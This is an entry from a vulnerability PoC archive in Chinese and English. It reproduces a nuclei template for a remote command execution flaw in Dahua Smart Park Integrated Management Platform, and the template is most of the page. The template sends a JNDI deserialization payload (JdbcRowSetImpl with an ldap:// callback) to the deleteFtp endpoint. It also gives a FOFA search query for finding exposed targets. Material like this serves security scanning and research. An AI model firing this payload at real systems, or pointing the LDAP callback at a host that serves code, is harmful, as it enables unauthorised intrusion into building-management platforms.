---
title: 'dahua-wpms-rce: Dahua Smart Park Integrated Management Platform - Remote Command Execution'
cve: ''
severity: 高危
type: ''
vendor: 大华
product: Dahua Smart Park Integrated Management Platform
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-wpms-rce.yaml
biupoc_url: https://poc.biu.life/ti/TRjWAlNETSzoXr4XTtfsOdncWOFlCzsSL6abfqNY1YDbeoUps9QKRT_4WO3iLA7_-T3uPgW_ZoeYkJ9o3l-uGy-EcPMopsgfiWEYUDoViYi2P_-4h0N8dsvvsbuWc-Mh49D3sKXlKTORQ6M
references:
- https://www.vulncheck.com/advisories/dahua-smart-park-integrated-management-platform-front-end-arbitrary-file-upload
- https://s4e.io/tools/dahua-smart-park-integrated-management-platform-rce-vulnerability-detection-scanner
- https://github.com/VulnExpo/nuclei-templates/blob/main/dahua-smart-park-deleteftp-rce.yaml
- https://www.vulncheck.com/advisories/dahua-eims-rce
- https://nvd.nist.gov/vuln/detail/CVE-2023-7309
- https://github.com/advisories/GHSA-44w2-cgm4-695p
- https://github.com/Vme18000yuan/FreePOC/blob/master/poc/pocsuite/dahua-zhyq-deleteftp-rce
- https://developer.aliyun.com/article/1333161
- https://vuldb.com/vuln/230800
- https://app.opencve.io/cve/?page=2&vendor=dahuasecurity
---

# dahua-wpms-rce: Dahua Smart Park Integrated Management Platform - Remote Command Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/TRjWAlNETSzoXr4XTtfsOdncWOFlCzsSL6abfqNY1YDbeoUps9QKRT_4WO3iLA7_-T3uPgW_ZoeYkJ9o3l-uGy-EcPMopsgfiWEYUDoViYi2P_-4h0N8dsvvsbuWc-Mh49D3sKXlKTORQ6M) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Dahua Smart Park Integrated Management Platform
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Dahua Smart Park Integrated Management Platform is vulnerable to RCE.

## PoC

```yaml
id: dahua-wpms-rce

info:
  name: Dahua Smart Park Integrated Management Platform - Remote Command Execution
  author: DhiyaneshDK
  severity: critical
  description: Dahua Smart Park Integrated Management Platform is vulnerable to RCE.
  reference:
    - https://github.com/Vme18000yuan/FreePOC/blob/master/poc/pocsuite/dahua-zhyq-deleteftp-rce.py
  metadata:
    max-request: 1
    fofa-query: body="src=\"/WPMS/asset/common/js/jsencrypt.min.js\""
  tags: rce,dahua,wpms,vuln

http:
  - raw:
      - |
        POST /CardSolution/card/accessControl/swingCardRecord/deleteFtp HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"ftpUrl":{"e":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},"f":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://{{interactsh-url}}","autoCommit":true}}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "autoCommit"
          - "set property error"
        condition: and

      - type: word
        part: interactsh_protocol # Confirms the DNS Interaction
        words:
          - "dns"
# digest: 4a0a00473045022100d66570a1c61d21102a6a86398f5bc4a627dd550b8f3f62004b85c022e8fcc5e702207206fdf9b3d8b3befe4b2f9a9242d041d9be6b484d470453e3f9b89ae1431b4f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_dahua-wpms-rce-dahua-smart-park-integrated-management-platform-remote-command-execution.yaml`](../../pocs/2025/2025_dahua-wpms-rce-dahua-smart-park-integrated-management-platform-remote-command-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/dahua/dahua-wpms-rce.yaml
- https://www.vulncheck.com/advisories/dahua-smart-park-integrated-management-platform-front-end-arbitrary-file-upload
- https://s4e.io/tools/dahua-smart-park-integrated-management-platform-rce-vulnerability-detection-scanner
- https://github.com/VulnExpo/nuclei-templates/blob/main/dahua-smart-park-deleteftp-rce.yaml
- https://www.vulncheck.com/advisories/dahua-eims-rce
- https://nvd.nist.gov/vuln/detail/CVE-2023-7309
- https://github.com/advisories/GHSA-44w2-cgm4-695p
- https://github.com/Vme18000yuan/FreePOC/blob/master/poc/pocsuite/dahua-zhyq-deleteftp-rce
- https://developer.aliyun.com/article/1333161
- https://vuldb.com/vuln/230800
- https://app.opencve.io/cve/?page=2&vendor=dahuasecurity
